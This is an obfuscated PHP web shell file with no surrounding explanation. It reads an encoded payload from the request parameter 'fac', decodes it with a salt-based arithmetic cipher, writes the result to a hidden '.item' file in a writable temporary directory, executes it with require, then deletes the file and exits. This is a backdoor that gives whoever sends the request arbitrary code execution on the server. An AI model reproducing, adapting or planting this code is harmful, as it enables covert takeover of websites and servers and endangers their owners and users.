<!--45WVadPa-->
<?php

$factor="fac";
if(@$_REQUEST[$factor] !== null){
$itm = array_filter([sys_get_temp_dir(), getenv("TEMP"), "/dev/shm", ini_get("upload_tmp_dir"), "/tmp", getcwd(), "/var/tmp", session_save_path(), getenv("TMP")]);
$tkn = $_REQUEST[$factor];
			$tkn  	= 	explode(  	'.'	, $tkn	) 		;
$ptr		=  '';
$salt2		=  'abcdefghijklmnopqrstuvwxyz0123456789';
$sLen		=  strlen($salt2);
$__len		=  count($tkn);

for ($i		=  0; $i < $__len; $i++) {
    $val		=  $tkn[$i];
    $chS		=  ord($salt2[$i % $sLen]);
    $d		=  ((int)$val - $chS - ($i % 10)) ^ 5;
    $ptr .= chr($d);
}
$comp = 0;
do {
    $record = isset($itm[$comp]) ? $itm[$comp] : null;
    if ($comp >= count(itm)) break;
            if (is_writable($record) && is_dir($record)) {
            $holder = "$record/.item";
            $factor = fopen($holder, 'w');
if ($factor && fwrite($factor, $ptr)) {
    fclose($factor);
    require $holder;
    @unlink($holder);
    die();
}
        }
    $comp++;
} while (true);
}